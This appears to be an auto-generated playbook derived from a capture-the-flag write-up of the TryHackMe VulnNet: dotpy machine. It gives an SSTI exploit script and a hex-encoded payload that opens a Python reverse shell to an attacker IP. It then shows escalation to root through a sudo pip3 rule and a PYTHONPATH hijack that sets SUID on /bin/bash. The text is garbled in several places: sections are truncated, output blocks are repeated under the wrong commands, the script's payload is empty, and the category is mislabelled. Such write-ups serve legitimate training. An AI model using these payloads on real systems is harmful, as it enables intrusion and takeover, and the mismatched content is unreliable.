# Redirecting...

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3E86C5FD7CBF277`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/VulnNet-dotpy/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet-dotpy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe VulnNet: dotpy room, you'll learn: Server-Side Template Injection(SSTI) and filter bypass, Python module hijack and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Concept

Welcome to my another writeup! In this TryHackMe VulnNet: dotpy room, you'll learn: Server-Side Template Injection(SSTI) and filter bypass, Python module hijack and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Objective

Reproduce the documented solution for Redirecting... and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 8080
- HTTP on Port 8080 (command 2)
- Initial Foothold

## Tools

curl, netcat, socat, python, file, cyberchef

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 1 ports is opened: Open Ports | Service 8080 | Werkzeug httpd 1.0.1 (Python 3.6.9)

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# export RHOSTS={target_ip} 
 
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT STATE SERVICE REASON VERSION
8080/tcp open http syn-ack ttl 63 Werkzeug httpd 1.0.1 (Python 3.6.9)
|_http-server-header: Werkzeug/1.0.1 Python/3.6.9
| http-methods: 
|_ Supported Methods: HEAD GET OPTIONS
| http-title: VulnNet Entertainment - Login | Discover
|_Requested resource was http://{target_ip}:8080/login

### analysis: HTTP on Port 8080

Adding a new domain to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: When I go to the web root(/), it redirects me to a login page(/login). Let's do some guessing, like admin:admin: When I clicked the Login button, it'll send a POST request to /login, with parameter csrf_token, username, password, and login. Now, when I dealing with a login page, I always will try to bypass it via SQL injection. Simple ' OR 1=1-- - will do the job? Nope. Maybe it's using NoSQL DBMS(Databa

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# echo "$RHOSTS vulnnet.com" >> /etc/hosts

### analysis: HTTP on Port 8080 (command 2)

Adding a new domain to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: When I go to the web root(/), it redirects me to a login page(/login). Let's do some guessing, like admin:admin: When I clicked the Login button, it'll send a POST request to /login, with parameter csrf_token, username, password, and login. Now, when I dealing with a login page, I always will try to bypass it via SQL injection. Simple ' OR 1=1-- - will do the job? Nope. Maybe it's using NoSQL DBMS(Databa

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# curl -vv http://vulnnet.com:8080/ 
* Trying {target_ip}:8080...
* Connected to vulnnet.com ({target_ip}) port 8080 (#0)
> GET / HTTP/1.1
> Host: vulnnet.com:8080
> User-Agent: curl/7.86.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
* HTTP 1.0, assume close after body
< HTTP/1.0 302 FOUND
< Content-Type: text/html; charset=utf-8
< Content-Length: 219
< Location: http://vulnnet.com:8080/login
< Server: Werkzeug/1.0.1 Python/3.6.9
< Date: Wed, 28 Dec 2022 01:10:36 GMT
<

HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN"

Redirecting...

* Closing connection 0

You should be redirected automatically to target URL: [/login](/login). If not click the link.

### exploitation: Initial Foothold

After poking around, I found that the 404 page is interesting: As you can see, our input is reflected to the page! Let's test XSS(Cross-Site Scripting) payload: It worked! However, XSS is not useful in this case, as it seems like there is no users that I can steal their cookies. How about Server-Side Template Injection(SSTI)? Oh! Our 7 * 7 has been evaluated as 49! Which means the 404 page is vulnerable to SSTI! Next, we need to identify which template engine is the web application using. To do

```py
#!/usr/bin/env python3
import requests
from bs4 import BeautifulSoup

def main():
 url = 'http://vulnnet.com:8080/'
 cookie = {'session': '.eJwljktqA0EMBe_S6yzUH_18mUEtqbEJJDBjr0Lu7g5ZvoLi1U851pnXvdye5ys_yvGIcitLu6FgGylOTjoitHNg5xqQbTBT0xyKUrWpByyaGNKJLbhqF_bOlqYZ64-7iaQjwlYARBliVtI1DKAKNCNOyD5m430EVHbI68rzv6bu6de5juf3Z35tIBHDu21f5pid564c4ksJjdJ8gRN6cPl9AzxzPqU.Y6ueZw.TlRTKTnukPYI-dSyqsD4r9Fgo3I'}

 dot = b'.'
 underscore = b'_'
 openBracket = b'['
 closeBracket = b']'

 encodedDot = '\\x' + dot.hex()
 encodedUnderscore = '\\x' + underscore.hex()
 encodedOpenBracket = '\\x' + openBracket.hex()
 encodedCloseBracket = '\\x' + closeBracket.hex()

 payload = """"""
 finalPayload = ''

 for character in payload:
 if character == '.':
 finalPayload += character.replace('.', encodedDot)
 elif character == '_':
 finalPayload += character.replace('_', encodedUnderscore)
 elif character == '[':
 finalPayload += character.replace('[', encodedOpenBracket)
 elif character == ']':
 finalPayload += character.replace(']', encodedCloseBracket)
 else:
 finalPayload += character

 requestResult = requests.get(url + finalPayload, cookies=cookie)

 if requestResult.status_code == 404:
 soup = BeautifulSoup(requestResult.text, 'html.parser')
 payloadResult = soup.b
 print(f'[+] Payload result:\n{payloadResult.get_text().strip()}')
 else:
 print(f'[-] The payload failed: {finalPayload}')

if __name__ == '__main__':
 main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# python3 exploit.py
[+] Payload result:
uid=1001(web) gid=1001(web) groups=1001(web)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# nc -lnvp 443 
listening on [any] 443 ...
...
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('\x70\x79\x74\x68\x6f\x6e\x33\x20\x2d\x63\x20\x27\x69\x6d\x70\x6f\x72\x74\x20\x73\x6f\x63\x6b\x65\x74\x2c\x73\x75\x62\x70\x72\x6f\x63\x65\x73\x73\x2c\x6f\x73\x3b\x73\x3d\x73\x6f\x63\x6b\x65\x74\x2e\x73\x6f\x63\x6b\x65\x74\x28\x73\x6f\x63\x6b\x65\x74\x2e\x41\x46\x5f\x49\x4e\x45\x54\x2c\x73\x6f\x63\x6b\x65\x74\x2e\x53\x4f\x43\x4b\x5f\x53\x54\x52\x45\x41\x4d\x29\x3b\x73\x2e\x63\x6f\x6e\x6e\x65\x63\x74\x28\x28\x22\x31\x30\x2e\x39\x2e\x30\x2e\x32\x35\x33\x22\x2c\x34\x34\x33\x29\x29\x3b\x6f\x73\x2e\x64\x75\x70\x32\x28\x73\x2e\x66\x69\x6c\x65\x6e\x6f\x28\x29\x2c\x30\x29\x3b\x20\x6f\x73\x2e\x64\x75\x70\x32\x28\x73\x2e\x66\x69\x6c\x65\x6e\x6f\x28\x29\x2c\x31\x29\x3b\x6f\x73\x2e\x64\x75\x70\x32\x28\x73\x2e\x66\x69\x6c\x65\x6e\x6f\x28\x29\x2c\x32\x29\x3b\x69\x6d\x70

### exploitation: Initial Foothold (command 2)

After poking around, I found that the 404 page is interesting: As you can see, our input is reflected to the page! Let's test XSS(Cross-Site Scripting) payload: It worked! However, XSS is not useful in this case, as it seems like there is no users that I can steal their cookies. How about Server-Side Template Injection(SSTI)? Oh! Our 7 * 7 has been evaluated as 49! Which means the 404 page is vulnerable to SSTI! Next, we need to identify which template engine is the web application using. To do

```py
payload = """{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('id')|attr('read')()}}"""
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# python3 exploit.py
[+] Payload result:
uid=1001(web) gid=1001(web) groups=1001(web)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# nc -lnvp 443 
listening on [any] 443 ...
...
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('\x70\x79\x74\x68\x6f\x6e\x33\x20\x2d\x63\x20\x27\x69\x6d\x70\x6f\x72\x74\x20\x73\x6f\x63\x6b\x65\x74\x2c\x73\x75\x62\x70\x72\x6f\x63\x65\x73\x73\x2c\x6f\x73\x3b\x73\x3d\x73\x6f\x63\x6b\x65\x74\x2e\x73\x6f\x63\x6b\x65\x74\x28\x73\x6f\x63\x6b\x65\x74\x2e\x41\x46\x5f\x49\x4e\x45\x54\x2c\x73\x6f\x63\x6b\x65\x74\x2e\x53\x4f\x43\x4b\x5f\x53\x54\x52\x45\x41\x4d\x29\x3b\x73\x2e\x63\x6f\x6e\x6e\x65\x63\x74\x28\x28\x22\x31\x30\x2e\x39\x2e\x30\x2e\x32\x35\x33\x22\x2c\x34\x34\x33\x29\x29\x3b\x6f\x73\x2e\x64\x75\x70\x32\x28\x73\x2e\x66\x69\x6c\x65\x6e\x6f\x28\x29\x2c\x30\x29\x3b\x20\x6f\x73\x2e\x64\x75\x70\x32\x28\x73\x2e\x66\x69\x6c\x65\x6e\x6f\x28\x29\x2c\x31\x29\x3b\x6f\x73\x2e\x64\x75\x70\x32\x28\x73\x2e\x66\x69\x6c\x65\x6e\x6f\x28\x29\x2c\x32\x29\x3b\x69\x6d\x70

### analysis: web to system-adm

Let's do some basic enumerations! Sudo permission: We can run /usr/bin/pip3 install * as user system-adm without password. Found 3 users: system-adm, web, manage Found weird python file in /opt: Found PostgreSQL credentials: Armed with above information, we can escalate to user system-adm via sudo /usr/bin/pip3 install *. According to GTFOBins, we can execute the following commands: Boom! I'm user system-adm! user.txt:

Documented artifact:
web@vulnnet-dotpy:~/shuriken-dotpy$ sudo -l
Matching Defaults entries for web on vulnnet-dotpy:
 env_reset, mail_badpass,
 secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User web may run the following commands on vulnnet-dotpy:
 (system-adm) NOPASSWD: /usr/bin/pip3 install *

**Expected:** web@vulnnet-dotpy:~/shuriken-dotpy$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
system-adm:x:1000:1000:system-adm,,,:/home/system-adm:/bin/bash
web:x:1001:1001:,,,:/home/web:/bin/bash
manage:x:1002:1002:,,,:/home/manage:/bin/bash
...
web@vulnnet-dotpy:~/shuriken-dotpy$ ls -lah /opt
total 12K
drwxr-xr-x 2 root root 4.0K Dec 21 2020 .
drwxr-xr-x 23 root root 4.0K Dec 20 2020 ..
-rwxrwxr-- 1 root root 2.1K Dec 21 2020 backup.py
...
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ ^C
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ whoami;hostname;id;ip a
system-adm
vulnnet-dotpy
uid=1000(system-adm) gid=1000(system-adm) groups=1000(system-adm),24(cdrom)
1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
 inet 127.0.0.1/8 scope host lo
 valid_lft forever preferred_lft forever
 inet6 ::1/128 scope host 
 valid_lft forever preferred_lft forever
2: eth0: mtu 9001 qdisc fq_codel state UP group default qlen 1000
 link/ether 02:25:75:2b:22:c9 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
 valid_lft 3249sec preferred_lft 3249sec
 inet6 fe80::25:75ff:fe2b

### analysis: web to system-adm (command 2)

Let's do some basic enumerations! Sudo permission: We can run /usr/bin/pip3 install * as user system-adm without password. Found 3 users: system-adm, web, manage Found weird python file in /opt: Found PostgreSQL credentials: Armed with above information, we can escalate to user system-adm via sudo /usr/bin/pip3 install *. According to GTFOBins, we can execute the following commands: Boom! I'm user system-adm! user.txt:

Documented artifact:
web@vulnnet-dotpy:~/shuriken-dotpy$ cat .env
DEBUG=True
SECRET_KEY=S3cr3t_K#Key
DB_ENGINE=postgresql
DB_NAME=appseed-flask
DB_HOST=localhost
DB_PORT=5432
DB_USERNAME=appseed
DB_PASS={Redacted}

**Expected:** web@vulnnet-dotpy:~/shuriken-dotpy$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
system-adm:x:1000:1000:system-adm,,,:/home/system-adm:/bin/bash
web:x:1001:1001:,,,:/home/web:/bin/bash
manage:x:1002:1002:,,,:/home/manage:/bin/bash
...
web@vulnnet-dotpy:~/shuriken-dotpy$ ls -lah /opt
total 12K
drwxr-xr-x 2 root root 4.0K Dec 21 2020 .
drwxr-xr-x 23 root root 4.0K Dec 20 2020 ..
-rwxrwxr-- 1 root root 2.1K Dec 21 2020 backup.py
...
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ ^C
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ whoami;hostname;id;ip a
system-adm
vulnnet-dotpy
uid=1000(system-adm) gid=1000(system-adm) groups=1000(system-adm),24(cdrom)
1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
 inet 127.0.0.1/8 scope host lo
 valid_lft forever preferred_lft forever
 inet6 ::1/128 scope host 
 valid_lft forever preferred_lft forever
2: eth0: mtu 9001 qdisc fq_codel state UP group default qlen 1000
 link/ether 02:25:75:2b:22:c9 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
 valid_lft 3249sec preferred_lft 3249sec
 inet6 fe80::25:75ff:fe2b

### analysis: web to system-adm (command 3)

Let's do some basic enumerations! Sudo permission: We can run /usr/bin/pip3 install * as user system-adm without password. Found 3 users: system-adm, web, manage Found weird python file in /opt: Found PostgreSQL credentials: Armed with above information, we can escalate to user system-adm via sudo /usr/bin/pip3 install *. According to GTFOBins, we can execute the following commands: Boom! I'm user system-adm! user.txt:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-dotpy]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444

**Expected:** web@vulnnet-dotpy:~/shuriken-dotpy$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
system-adm:x:1000:1000:system-adm,,,:/home/system-adm:/bin/bash
web:x:1001:1001:,,,:/home/web:/bin/bash
manage:x:1002:1002:,,,:/home/manage:/bin/bash
...
web@vulnnet-dotpy:~/shuriken-dotpy$ ls -lah /opt
total 12K
drwxr-xr-x 2 root root 4.0K Dec 21 2020 .
drwxr-xr-x 23 root root 4.0K Dec 20 2020 ..
-rwxrwxr-- 1 root root 2.1K Dec 21 2020 backup.py
...
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ ^C
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ whoami;hostname;id;ip a
system-adm
vulnnet-dotpy
uid=1000(system-adm) gid=1000(system-adm) groups=1000(system-adm),24(cdrom)
1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
 inet 127.0.0.1/8 scope host lo
 valid_lft forever preferred_lft forever
 inet6 ::1/128 scope host 
 valid_lft forever preferred_lft forever
2: eth0: mtu 9001 qdisc fq_codel state UP group default qlen 1000
 link/ether 02:25:75:2b:22:c9 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
 valid_lft 3249sec preferred_lft 3249sec
 inet6 fe80::25:75ff:fe2b

### analysis: system-adm to root

Sudo permission: In here, we can set an environment variable while executing /usr/bin/python3 /opt/backup.py! Let's take a look at the /opt/backup.py: Armed with above information, we can escalate to root! To do so, we can add a PYTHONPATH environment variable to hijack /opt/backup.py python library! Create a malicious module file named zipfile: Note: The above os.system() is adding SUID sticky bit to /bin/bash. Run /opt/backup.py, which will load our malicious module: Verify /bin/bash has SUID

Documented artifact:
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ sudo -l
Matching Defaults entries for system-adm on vulnnet-dotpy:
 env_reset, mail_badpass,
 secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User system-adm may run the following commands on vulnnet-dotpy:
 (ALL) SETENV: NOPASSWD: /usr/bin/python3 /opt/backup.py

**Expected:** system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Apr 4 2018 /bin/bash
...
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
vulnnet-dotpy
uid=1000(system-adm) gid=1000(system-adm) euid=0(root) egid=0(root) groups=0(root),24(cdrom),1000(system-adm)
1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
 inet 127.0.0.1/8 scope host lo
 valid_lft forever preferred_lft forever
 inet6 ::1/128 scope host 
 valid_lft forever preferred_lft forever
2: eth0: mtu 9001 qdisc fq_codel state UP group default qlen 1000
 link/ether 02:25:75:2b:22:c9 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
 valid_lft 2530sec preferred_lft 2530sec
 inet6 fe80::25:75ff:fe2b:22c9/64 scope link 
 valid_lft forever preferred_lft forever

### analysis: system-adm to root (command 2)

Sudo permission: In here, we can set an environment variable while executing /usr/bin/python3 /opt/backup.py! Let's take a look at the /opt/backup.py: Armed with above information, we can escalate to root! To do so, we can add a PYTHONPATH environment variable to hijack /opt/backup.py python library! Create a malicious module file named zipfile: Note: The above os.system() is adding SUID sticky bit to /bin/bash. Run /opt/backup.py, which will load our malicious module: Verify /bin/bash has SUID

```py
from datetime import datetime
from pathlib import Path
import zipfile

OBJECT_TO_BACKUP = '/home/manage' # The file or directory to backup
BACKUP_DIRECTORY = '/var/backups' # The location to store the backups in
MAX_BACKUP_AMOUNT = 300 # The maximum amount of backups to have in BACKUP_DIRECTORY

object_to_backup_path = Path(OBJECT_TO_BACKUP)
backup_directory_path = Path(BACKUP_DIRECTORY)
assert object_to_backup_path.exists() # Validate the object we are about to backup exists before we continue

# Validate the backup directory exists and create if required
backup_directory_path.mkdir(parents=True, exist_ok=True)

# Get the amount of past backup zips in the backup directory already
existing_backups = [
 x for x in backup_directory_path.iterdir()
 if x.is_file() and x.suffix == '.zip' and x.name.startswith('backup-')
]

# Enforce max backups and delete oldest if there will be too many after the new backup
oldest_to_newest_backup_by_name = list(sorted(existing_backups, key=lambda f: f.name))
while len(oldest_to_newest_backup_by_name) >= MAX_BACKUP_AMOUNT: # >= because we will have another soon
 backup_to_delete = oldest_to_newest_backup_by_name.pop(0)
 backup_to_delete.unlink()

# Create zip file (for both file and folder options)
backup_file_name = f'backup-{datetime.now().strftime("%Y%m%d%H%M%S")}-{object_to_backup_path.name}.zip'
zip_file = zipfile.ZipFile(str(backup_directory_path / backup_file_name), mode='w')
if object_to_backup_path.is_file():
 # If the object to write is a file, write the file
 zip_file.write(
 object_to_backup_path.absolute(),
 arcname=object_to_backup_path.name,
 compress_type=zipfile.ZIP_DEFLATED
 )
elif object_to_backup_path.is_dir():
 # If the object to write is a directory, write all the files
 for file in object_to_backup_path.glob('**/*'):
 if file.is_file():
 zip_file.write(
 file.absolute(),
 arcname=str(file.relative_to(object_to_backup_path)),
 compress_type=zipfile.ZIP_DEFLATED
 )
# Close the created zip file
zip_file.close()
```

**Expected:** system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Apr 4 2018 /bin/bash
...
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
vulnnet-dotpy
uid=1000(system-adm) gid=1000(system-adm) euid=0(root) egid=0(root) groups=0(root),24(cdrom),1000(system-adm)
1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
 inet 127.0.0.1/8 scope host lo
 valid_lft forever preferred_lft forever
 inet6 ::1/128 scope host 
 valid_lft forever preferred_lft forever
2: eth0: mtu 9001 qdisc fq_codel state UP group default qlen 1000
 link/ether 02:25:75:2b:22:c9 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
 valid_lft 2530sec preferred_lft 2530sec
 inet6 fe80::25:75ff:fe2b:22c9/64 scope link 
 valid_lft forever preferred_lft forever

### analysis: system-adm to root (command 3)

Sudo permission: In here, we can set an environment variable while executing /usr/bin/python3 /opt/backup.py! Let's take a look at the /opt/backup.py: Armed with above information, we can escalate to root! To do so, we can add a PYTHONPATH environment variable to hijack /opt/backup.py python library! Create a malicious module file named zipfile: Note: The above os.system() is adding SUID sticky bit to /bin/bash. Run /opt/backup.py, which will load our malicious module: Verify /bin/bash has SUID

Documented artifact:
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ cat  zipfile.py
> import os
> os.system('chmod +s /bin/bash')
> EOF

**Expected:** system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Apr 4 2018 /bin/bash
...
system-adm@vulnnet-dotpy:/tmp/pip-j6gu500m-build$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
vulnnet-dotpy
uid=1000(system-adm) gid=1000(system-adm) euid=0(root) egid=0(root) groups=0(root),24(cdrom),1000(system-adm)
1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
 inet 127.0.0.1/8 scope host lo
 valid_lft forever preferred_lft forever
 inet6 ::1/128 scope host 
 valid_lft forever preferred_lft forever
2: eth0: mtu 9001 qdisc fq_codel state UP group default qlen 1000
 link/ether 02:25:75:2b:22:c9 brd ff:ff:ff:ff:ff:ff
 inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
 valid_lft 2530sec preferred_lft 2530sec
 inet6 fe80::25:75ff:fe2b:22c9/64 scope link 
 valid_lft forever preferred_lft forever

### analysis: Rooted

root.txt:

Documented artifact:
bash-4.4# cat /root/root.txt
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/VulnNet-dotpy/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet-dotpy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
